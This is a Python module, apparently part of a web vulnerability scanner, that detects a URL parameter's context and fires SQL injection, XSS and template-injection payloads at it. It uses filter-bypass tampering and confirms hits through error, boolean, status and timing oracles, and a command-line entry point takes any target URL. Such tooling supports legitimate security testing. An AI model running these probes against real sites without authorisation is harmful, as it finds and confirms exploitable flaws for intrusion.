"""
Payload Engine — ties everything together. Supports GET and POST.
"""

import time
from urllib.parse import urlparse, parse_qs

from .context_detector import detect_param_context
from .oracle_engine import (
    oracle_error, oracle_boolean, oracle_time,
    oracle_content_diff, oracle_status_diff,
)
from .tamper_engine import sql_tampers, xss_tampers
from .request_helper import extract_params


SQL_BASE_PAYLOADS = [
    "'", "' OR '1'='1", "' OR '1'='2", "' AND 1=1--", "' AND 1=2--",
    "'; SELECT SLEEP(5);--", "'; SELECT pg_sleep(5);--",
    "' UNION SELECT NULL--", "') OR ('1'='1", "1 OR 1=1", "1 AND 1=2",
]

SQL_NUMERIC_PAYLOADS = ["1", "1 OR 1=1", "1 AND 1=2", "1; SELECT SLEEP(5);--"]

XSS_BASE_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "'\"><script>alert(1)</script>",
    "javascript:alert(1)",
]

SSTI_BASE_PAYLOADS = ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{7*'7'}}"]

# For unknown context: only strategic probes (fast, no tampering)
UNKNOWN_BASE_PAYLOADS = ["'", '"', "{{7*7}}"]


def base_payloads_for(context: str) -> list:
    ctx = (context or "").lower()
    if ctx.startswith("sql_"):
        if ctx == "sql_numeric":
            return SQL_NUMERIC_PAYLOADS
        return SQL_BASE_PAYLOADS
    if ctx.startswith("html_") or ctx == "html_body" or ctx == "js_string":
        return XSS_BASE_PAYLOADS
    if ctx.startswith("ssti_"):
        return SSTI_BASE_PAYLOADS
    # unknown — strategic probes only
    return UNKNOWN_BASE_PAYLOADS


def tampers_for(context: str, payload: str) -> list:
    ctx = (context or "").lower()
    if ctx.startswith("html_") or ctx == "html_body" or ctx == "js_string":
        return xss_tampers(payload, include_original=True)
    if ctx.startswith("sql_"):
        return sql_tampers(payload, include_original=True)
    # unknown — no tampering (we don't know what kind of filter to bypass)
    return [("original", payload)]


def _is_transport_failure(result: dict) -> bool:
    evidence = str(result.get("evidence") or "").lower()
    return evidence.startswith(("blocked", "network:", "too many redirects", "redirect handling")) or evidence == "request failed"


def confirm_payload(url, param, payload, context,
                    method="GET", body=None, content_type=None):
    """Try oracles in order: error → boolean → status_diff → time.

    For unknown context: conservative — SQL oracles only, NO content_diff.
    """
    ctx = (context or "").lower()

    if ctx.startswith("sql_"):
        r = oracle_error(url, param, payload,
                         method=method, body=body, content_type=content_type)
        if r["confirmed"] or _is_transport_failure(r):
            return r

        r = oracle_boolean(url, param,
                           payload + " AND '1'='1",
                           payload + " AND '1'='2",
                           method=method, body=body, content_type=content_type)
        if r["confirmed"] or _is_transport_failure(r):
            return r

        r = oracle_status_diff(url, param,
                               payload, payload + " AND 1=2--",
                               method=method, body=body, content_type=content_type)
        if r["confirmed"] or _is_transport_failure(r):
            return r

        r = oracle_time(url, param, dbms="sqlite", threshold=3.0,
                        method=method, body=body, content_type=content_type)
        if r["confirmed"] or _is_transport_failure(r):
            return r

        return {"confirmed": False, "oracle": "sql-none",
                "confidence": 0.0, "evidence": "no SQL oracle triggered"}

    if ctx.startswith("html_") or ctx == "html_body" or ctx == "js_string":
        return oracle_content_diff(url, param, payload,
                                   method=method, body=body, content_type=content_type)

    if ctx.startswith("ssti_"):
        return oracle_content_diff(url, param, payload,
                                   method=method, body=body, content_type=content_type)

    # UNKNOWN context — conservative: SQL oracles only, NO content_diff
    r = oracle_error(url, param, payload,
                     method=method, body=body, content_type=content_type)
    if r["confirmed"] or _is_transport_failure(r):
        return r

    r = oracle_status_diff(url, param,
                           payload, payload + " AND 1=2--",
                           method=method, body=body, content_type=content_type)
    if r["confirmed"] or _is_transport_failure(r):
        return r

    return {"confirmed": False, "oracle": "unknown-context",
            "confidence": 0.0,
            "evidence": "context unknown; SQL oracles returned negative"}


def analyze_and_confirm(url, param,
                        try_tampers=True,
                        max_variants_per_base=5,
                        method="GET", body=None, content_type=None):
    t0 = time.monotonic()

    ctx_info = detect_param_context(url, param,
                                    method=method, body=body,
                                    content_type=content_type)
    context = ctx_info["context"]

    result = {
        "param": param,
        "context": context,
        "context_confidence": ctx_info["confidence"],
        "confirmed": False,
        "payload": None,
        "oracle": None,
        "evidence": None,
        "tried": 0,
    }

    if _is_transport_failure({"evidence": ctx_info.get("evidence")}) or str(ctx_info.get("evidence", "")).lower().startswith("blocked"):
        result["evidence"] = ctx_info["evidence"]
        result["oracle"] = "blocked" if str(ctx_info["evidence"]).lower().startswith("blocked") else "error"
        result["tried"] = 0
        result["elapsed"] = round(time.monotonic() - t0, 2)
        return result

    bases = base_payloads_for(context)

    for base in bases:
        if try_tampers and context != "unknown":
            variants = tampers_for(context, base)
            variants = variants[:max_variants_per_base]
        else:
            variants = [("original", base)]

        for tamper_name, payload in variants:
            result["tried"] += 1
            r = confirm_payload(url, param, payload, context,
                                method=method, body=body,
                                content_type=content_type)
            if _is_transport_failure(r):
                result["oracle"] = "blocked" if str(r["evidence"]).lower().startswith("blocked") else "error"
                result["evidence"] = r["evidence"]
                result["elapsed"] = round(time.monotonic() - t0, 2)
                return result
            if r["confirmed"]:
                result["confirmed"] = True
                result["payload"] = payload
                result["oracle"] = f"{r['oracle']} (tamper={tamper_name})"
                result["evidence"] = r["evidence"]
                result["elapsed"] = round(time.monotonic() - t0, 2)
                return result

    if result["evidence"] is None:
        result["evidence"] = "all payload variants returned negative"
    result["elapsed"] = round(time.monotonic() - t0, 2)
    return result


if __name__ == "__main__":
    import sys
    args = sys.argv[1:]
    if not args:
        print('usage: python -m core.payload_engine "<url>" [param] '
              '[--method POST --body \'...\' --content-type ...]')
        sys.exit(1)

    target = args[0]
    param = None
    method = "GET"
    body = None
    content_type = None

    i = 1
    while i < len(args):
        a = args[i]
        if a == "--method":
            method = args[i + 1]; i += 2
        elif a == "--body":
            body = args[i + 1]; i += 2
        elif a == "--content-type":
            content_type = args[i + 1]; i += 2
        elif not a.startswith("--") and param is None:
            param = a; i += 1
        else:
            i += 1

    if not param:
        params = extract_params(target, method, body, content_type)
        if not params:
            print("No parameters found."); sys.exit(1)
    else:
        params = [param]

    for p in params:
        print(f"\n=== Parameter: {p} ===")
        r = analyze_and_confirm(target, p,
                                method=method, body=body,
                                content_type=content_type)
        print(f"  context: {r['context']} (confidence={r['context_confidence']:.0%})")
        print(f"  tried:   {r['tried']} payload variants")
        if r["confirmed"]:
            print(f"  ✅ CONFIRMED")
            print(f"     payload:  {r['payload']!r}")
            print(f"     oracle:   {r['oracle']}")
            print(f"     evidence: {r['evidence']}")
        else:
            print(f"  ❌ NOT CONFIRMED")
            print(f"     evidence: {r['evidence']}")
        print(f"  elapsed: {r['elapsed']}s")